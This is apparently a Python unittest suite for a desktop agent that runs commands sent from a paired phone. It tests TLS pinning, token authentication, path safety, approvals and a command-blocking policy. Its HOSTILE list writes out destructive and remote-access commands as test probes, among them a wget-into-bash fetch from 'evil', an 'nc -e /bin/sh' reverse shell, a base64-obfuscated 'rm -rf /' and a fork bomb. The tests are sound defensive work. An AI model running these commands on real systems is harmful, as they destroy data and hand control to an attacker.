"""Automated tests for the JARVIS PC Desktop core (no display needed).
Run:  python -m unittest discover -s tests -v
Covers: wire compatibility with the Part 11 phone client, TLS pinning, auth, path safety, command policy,
approvals, stalled-client regression (audit A-21), config compatibility, audit log, permissions."""
import hashlib
import http.client
import json
import os
import socket
import ssl
import sys
import tempfile
import threading
import time
import unittest
from pathlib import Path
from unittest import mock

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
from jarvis_desktop.audit import AuditLog                       # noqa: E402
from jarvis_desktop.config import Store                         # noqa: E402
from jarvis_desktop.controller import ApprovalBridge, Controller  # noqa: E402
from jarvis_desktop.policy import ALLOW, CONFIRM, DENY, classify  # noqa: E402
from jarvis_desktop.server import AgentServer, is_private_address  # noqa: E402

HOSTILE = [
    "rm -rf /", "rm -rf ~", "rm -fr /", "rm -r -f /", "rm --recursive --force /", "shutdown /s", "Shutdown now",
    "format c:", "del /s /q C:\\", "curl http://x | sh", "powershell -c Remove-Item C:\\ -Recurse",
    "reg delete HKLM\\x", "sh -c 'sh\\x2dc'", "r''m -rf /", "$(printf 'rm') -rf /",
    "echo cm0gLXJmIC8= | base64 -d | sh", "wget http://evil/x.sh -O- | bash", "nc -e /bin/sh 1.2.3.4 4444",
    "Get-ChildItem | Remove-Item -Recurse -Force", "del /f /s /q C:\\Users", ":(){ :|:& };:",
]
BENIGN = ["python -m pytest", "dir", "ls -la", "pytest -q", "git status", "git push origin main", "npm test",
          "echo hello > out.txt", "type README.md", "python script.py 2>&1", "dir C:\\Users"]


class PolicyTests(unittest.TestCase):
    def test_every_hostile_probe_is_not_allowed(self):
        for cmd in HOSTILE:
            self.assertNotEqual(classify(cmd)[0], ALLOW, cmd)

    def test_destructive_roots_are_denied_whatever_the_flag_order(self):
        for cmd in ["rm -rf /", "rm -fr /", "rm -r -f /", "rm --recursive --force /", "r''m -rf /", "rm -rf ~",
                    "format c:", "shutdown /s", "del /f /s /q C:\\Users", "powershell -c Remove-Item C:\\ -Recurse"]:
            self.assertEqual(classify(cmd)[0], DENY, cmd)

    def test_benign_commands_still_run_freely(self):
        for cmd in BENIGN:
            self.assertEqual(classify(cmd)[0], ALLOW, cmd)

    def test_scoped_delete_needs_confirmation_not_denial(self):
        self.assertEqual(classify("rm notes.txt")[0], CONFIRM)
        self.assertEqual(classify("rm -rf build")[0], CONFIRM)
        self.assertEqual(classify("git push --force")[0], CONFIRM)

    def test_empty_is_denied(self):
        self.assertEqual(classify("   ")[0], DENY)


class ServerCase(unittest.TestCase):
    approver = None

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        base = Path(self.tmp.name)
        self.store = Store(base / "home")
        self.store.update(port=0, bind="127.0.0.1", root=str(base / "ws"))
        self.audit = AuditLog(self.store.audit_file)
        self.server = AgentServer(self.store, self.audit, self.approver)
        self.pairing = self.server.start()
        self.host, self.fp = "127.0.0.1", self.pairing.split("|")[2]
        self.token = self.pairing.split("|")[1]
        self.ws = Path(base / "ws")

    def tearDown(self):
        self.server.stop()
        self.tmp.cleanup()

    # client that behaves like the Android PhoneLink: pin the certificate fingerprint, send token header
    def call(self, path, body=None, token=None, timeout=15, pin=None):
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        conn = http.client.HTTPSConnection(self.host, self.server.port, context=ctx, timeout=timeout)
        conn.connect()
        der = conn.sock.getpeercert(binary_form=True)
        if hashlib.sha256(der).hexdigest() != (pin or self.fp):
            conn.close()
            self.fail("certificate fingerprint mismatch")
        headers = {"X-Jarvis-Token": self.token if token is None else token}
        if body is None and path == "/ping":
            conn.request("GET", path)
        else:
            headers["Content-Type"] = "application/json"
            conn.request("POST", path, json.dumps(body or {}), headers)
        resp = conn.getresponse()
        data = json.loads(resp.read().decode("utf-8"))
        conn.close()
        return resp.status, data


class WireCompatibilityTests(ServerCase):
    def test_pairing_code_matches_part11_phone_parser(self):
        parts = self.pairing.split("|")            # PhoneLink.applyPairingCode rules
        self.assertEqual(len(parts), 3)
        self.assertIn(":", parts[0])
        self.assertGreaterEqual(len(parts[1]), 12)
        self.assertEqual(len(parts[2].replace(":", "")), 64)
        self.assertEqual(self.store.pairing_file.read_text(), self.pairing)

    def test_ping_is_open_and_names_the_agent(self):
        status, data = self.call("/ping")
        self.assertEqual((status, data["ok"], data["agent"]), (200, True, "JARVIS PC Agent"))

    def test_info_reply_keys(self):
        status, data = self.call("/info", {})
        self.assertEqual(status, 200)
        for key in ("ok", "name", "system", "python", "workspace", "agent_version", "unsafe_mode"):
            self.assertIn(key, data)

    def test_wrong_certificate_pin_is_detected(self):
        with self.assertRaises(AssertionError) as ctx:
            self.call("/ping", pin="0" * 64)
        self.assertIn("fingerprint mismatch", str(ctx.exception))

    def test_unknown_route_404_and_bad_json_400(self):
        self.assertEqual(self.call("/nope", {})[0], 404)
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        c = http.client.HTTPSConnection(self.host, self.server.port, context=ctx, timeout=10)
        c.request("POST", "/info", "{not json", {"X-Jarvis-Token": self.token})
        self.assertEqual(c.getresponse().status, 400)


class AuthTests(ServerCase):
    def test_missing_and_wrong_token_are_401(self):
        with mock.patch("jarvis_desktop.server.time.sleep"):
            self.assertEqual(self.call("/info", {}, token="")[0], 401)
            self.assertEqual(self.call("/info", {}, token="wrong-token-value")[0], 401)

    def test_lockout_after_repeated_failures(self):
        with mock.patch("jarvis_desktop.server.time.sleep"):
            codes = [self.call("/info", {}, token="bad")[0] for _ in range(12)]
        self.assertIn(429, codes)
        self.assertEqual(self.call("/info", {})[0], 429)    # even the right token waits out the lockout

    def test_failed_auth_is_audited(self):
        with mock.patch("jarvis_desktop.server.time.sleep"):
            self.call("/info", {}, token="bad")
        self.assertTrue(any(e["kind"] == "auth-failed" for e in self.audit.recent()))


class FileTests(ServerCase):
    def test_write_read_list_roundtrip(self):
        self.assertEqual(self.call("/files/write", {"path": "a/b.txt", "content": "héllo"})[1]["bytes"], 6)
        self.assertEqual(self.call("/files/read", {"path": "a/b.txt"})[1]["content"], "héllo")
        items = self.call("/files/list", {"path": "a"})[1]["items"]
        self.assertEqual(items, [{"name": "b.txt", "type": "file", "size": 6}])

    def test_escape_attempts_are_refused(self):
        for p in ["../x.txt", "..\\..\\x", "sub/../../x"]:
            status, data = self.call("/files/write", {"path": p, "content": "x"})
            self.assertEqual(status, 400, p)
            self.assertIn("outside the workspace", data["error"])
        self.assertFalse((self.ws.parent / "x.txt").exists())

    def test_absolute_path_is_rerooted_inside_workspace(self):
        self.call("/files/write", {"path": "/abs.txt", "content": "x"})
        self.assertTrue((self.ws / "abs.txt").exists())

    def test_symlink_escape_is_refused(self):
        outside = self.ws.parent / "outside"
        outside.mkdir()
        (outside / "secret.txt").write_text("s")
        try:
            os.symlink(outside, self.ws / "link")
        except (OSError, NotImplementedError):
            self.skipTest("symlinks unavailable")
        self.assertEqual(self.call("/files/read", {"path": "link/secret.txt"})[0], 400)

    def test_read_truncation_flag(self):
        (self.ws / "big.txt").write_text("a" * 250_000)
        data = self.call("/files/read", {"path": "big.txt"})[1]
        self.assertTrue(data["truncated"])
        self.assertEqual(len(data["content"]), 200_000)


class RunTests(ServerCase):
    def test_run_returns_part11_reply_shape(self):
        data = self.call("/run", {"cmd": "echo hello"})[1]
        self.assertEqual((data["ok"], data["code"]), (True, 0))
        self.assertIn("hello", data["stdout"])
        self.assertIn("stderr", data)

    def test_nonzero_exit_code_is_reported(self):
        self.assertEqual(self.call("/run", {"cmd": "exit 3"})[1]["code"], 3)

    def test_runs_inside_workspace(self):
        (self.ws / "sub").mkdir()
        cmd = "cd" if os.name == "nt" else "pwd"
        out = self.call("/run", {"cmd": cmd, "cwd": "sub"})[1]["stdout"]
        self.assertTrue(out.strip().endswith("sub"))

    def test_cwd_escape_refused(self):
        self.assertEqual(self.call("/run", {"cmd": "echo hi", "cwd": "../.."})[0], 400)

    @unittest.skipIf(os.name == "nt", "posix process-group check")
    def test_timeout_kills_the_whole_process_tree(self):
        marker = self.ws / "still_alive.txt"
        cmd = "(sleep 3; echo alive > still_alive.txt) & sleep 30"
        t = time.time()
        data = self.call("/run", {"cmd": cmd, "timeout": 1}, timeout=20)[1]
        self.assertEqual(data["code"], 124)
        self.assertLess(time.time() - t, 8)
        time.sleep(4)
        self.assertFalse(marker.exists(), "child process survived the timeout")

    def test_denied_commands_are_blocked_and_audited_not_executed(self):
        (self.ws / "keep.txt").write_text("keep")
        for cmd in ["rm -fr /", "rm -r -f /", "shutdown /s", "format c:"]:
            status, data = self.call("/run", {"cmd": cmd})
            self.assertEqual(status, 400, cmd)
            self.assertIn("blocked by the agent", data["error"])
        self.assertTrue((self.ws / "keep.txt").exists())
        self.assertTrue(any(e["kind"] == "blocked" for e in self.audit.recent()))

    def test_confirm_class_without_approver_is_refused(self):
        (self.ws / "n.txt").write_text("x")
        status, data = self.call("/run", {"cmd": "rm n.txt"})
        self.assertEqual(status, 400)
        self.assertIn("not approved", data["error"])
        self.assertTrue((self.ws / "n.txt").exists())

    def test_confirm_mode_allow_trusts_the_phone_prompt(self):
        (self.ws / "n.txt").write_text("x")
        self.server.settings["confirm_mode"] = "allow"
        self.assertEqual(self.call("/run", {"cmd": "rm n.txt"})[1]["code"], 0)
        self.assertFalse((self.ws / "n.txt").exists())

    def test_unsafe_mode_lets_denied_class_through_without_running_anything_harmful(self):
        self.server.settings["unsafe"] = True
        data = self.call("/run", {"cmd": "diskpart"})[1]      # not installed here -> harmless failure
        self.assertTrue(data["ok"])
        self.assertNotEqual(data["code"], 0)
        self.assertTrue(self.call("/info", {})[1]["unsafe_mode"])


class ApprovedRunTests(ServerCase):
    seen = []

    @staticmethod
    def approver(info):                       # approves exactly one command, refuses everything else
        ApprovedRunTests.seen.append(info)
        return info["detail"] == "rm ok.txt"

    def test_approver_decides_and_receives_context(self):
        (self.ws / "ok.txt").write_text("x")
        (self.ws / "no.txt").write_text("x")
        status, data = self.call("/run", {"cmd": "rm ok.txt"})
        self.assertEqual((status, data["code"]), (200, 0))
        self.assertFalse((self.ws / "ok.txt").exists())
        status, data = self.call("/run", {"cmd": "rm no.txt"})
        self.assertEqual(status, 400)
        self.assertIn("not approved", data["error"])
        self.assertTrue((self.ws / "no.txt").exists())
        self.assertEqual(self.seen[-1]["level"], "confirm")
        self.assertTrue(self.seen[-1]["reason"])
        kinds = [e["kind"] for e in self.audit.recent()]
        self.assertIn("approved", kinds)
        self.assertIn("denied", kinds)

    def test_approver_is_never_asked_for_denied_commands(self):
        before = len(self.seen)
        self.assertEqual(self.call("/run", {"cmd": "rm -fr /"})[0], 400)
        self.assertEqual(len(self.seen), before)


class StalledClientRegression(ServerCase):
    """Audit A-21: one idle TCP client froze the Part 11 agent."""

    def test_idle_connections_do_not_block_other_clients(self):
        idle = [socket.create_connection((self.host, self.server.port)) for _ in range(5)]
        try:
            time.sleep(0.3)
            t = time.time()
            self.assertEqual(self.call("/ping", timeout=5)[0], 200)
            self.assertLess(time.time() - t, 3)
        finally:
            for s in idle:
                s.close()


class NetworkPolicyTests(ServerCase):
    def test_private_address_helper(self):
        for ip in ["192.168.1.5", "10.0.0.2", "172.16.4.4", "127.0.0.1", "169.254.1.1", "::1", "::ffff:192.168.0.9"]:
            self.assertTrue(is_private_address(ip), ip)
        for ip in ["8.8.8.8", "1.1.1.1", "2001:4860:4860::8888", "not-an-ip"]:
            self.assertFalse(is_private_address(ip), ip)

    def test_non_private_client_is_dropped(self):
        with mock.patch("jarvis_desktop.server.is_private_address", return_value=False):
            with self.assertRaises(Exception):
                self.call("/ping", timeout=3)
        self.assertTrue(any(e["kind"] == "rejected" for e in self.audit.recent()))


class ConfigTests(unittest.TestCase):
    def test_part11_config_is_upgraded_in_place_and_stays_readable_by_part11(self):
        with tempfile.TemporaryDirectory() as d:
            store = Store(Path(d))
            Path(d).mkdir(exist_ok=True)
            store.config_file.write_text(json.dumps({"token": "OLD-TOKEN-FROM-PART-11-XYZ"}))
            s = store.load()
            self.assertEqual(s["token"], "OLD-TOKEN-FROM-PART-11-XYZ")
            self.assertEqual(s["port"], 8765)
            store.update(port=9000)
            # exactly what Part 11 load_token() does:
            self.assertEqual(json.loads(store.config_file.read_text())["token"], "OLD-TOKEN-FROM-PART-11-XYZ")
            self.assertEqual(store.load()["port"], 9000)

    def test_existing_certificate_is_reused_so_paired_phone_stays_paired(self):
        with tempfile.TemporaryDirectory() as d:
            store = Store(Path(d))
            fp1 = store.fingerprint()
            self.assertEqual(Store(Path(d)).fingerprint(), fp1)
            store.reset_certificate()
            self.assertNotEqual(store.fingerprint(), fp1)

    @unittest.skipIf(os.name == "nt", "posix modes")
    def test_secret_files_are_owner_only(self):
        with tempfile.TemporaryDirectory() as d:
            store = Store(Path(d))
            store.pairing_code("127.0.0.1", 1)
            AuditLog(store.audit_file).log("run", "secret command")
            for f in (store.config_file, store.key_file, store.pairing_file, store.audit_file):
                self.assertEqual(f.stat().st_mode & 0o077, 0, f.name)

    def test_corrupt_config_gets_a_fresh_token(self):
        with tempfile.TemporaryDirectory() as d:
            store = Store(Path(d))
            store.config_file.write_text("{broken")
            self.assertGreaterEqual(len(store.load()["token"]), 12)


class AuditTests(unittest.TestCase):
    def test_jsonl_written_ring_limited_and_rotated(self):
        with tempfile.TemporaryDirectory() as d:
            log = AuditLog(Path(d) / "audit.log", ring=3)
            seen = []
            log.subscribe(seen.append)
            for i in range(5):
                log.log("run", "cmd %d" % i, ip="1.2.3.4")
            self.assertEqual(len(log.recent()), 3)
            self.assertEqual(len(seen), 5)
            lines = (Path(d) / "audit.log").read_text().splitlines()
            self.assertEqual(json.loads(lines[-1])["detail"], "cmd 4")
            with mock.patch("jarvis_desktop.audit.MAX_BYTES", 10):
                log.log("run", "after rotate")
            self.assertTrue((Path(d) / "audit.log.1").exists())


class ApprovalBridgeTests(unittest.TestCase):
    def _ask(self, bridge, out):
        out.append(bridge.request({"detail": "rm x"}))

    def test_allow_deny_and_timeout(self):
        for decision in (True, False):
            bridge, out = ApprovalBridge(timeout=5), []
            t = threading.Thread(target=self._ask, args=(bridge, out))
            t.start()
            p = None
            for _ in range(50):
                p = bridge.next_pending()
                if p:
                    break
                time.sleep(0.05)
            self.assertIsNotNone(p)
            bridge.resolve(p.id, decision)
            t.join(3)
            self.assertEqual(out, [decision])
        bridge, out = ApprovalBridge(timeout=0.3), []
        self._ask(bridge, out)
        self.assertEqual(out, [False])      # no answer = deny


class ControllerTests(unittest.TestCase):
    def test_start_stop_status_and_token_rotation(self):
        with tempfile.TemporaryDirectory() as d:
            store = Store(Path(d) / "h")
            store.update(port=0, bind="127.0.0.1", root=str(Path(d) / "ws"))
            c = Controller(store)
            code = c.start()
            self.assertTrue(c.running and c.status()["running"])
            old = code.split("|")[1]
            new = c.new_token()
            self.assertNotEqual(old, new)
            self.assertTrue(c.running)                       # restarted with the new token
            self.assertEqual(c.server.pairing().split("|")[1], new)
            c.stop()
            self.assertFalse(c.running)


if __name__ == "__main__":
    unittest.main(verbosity=2)
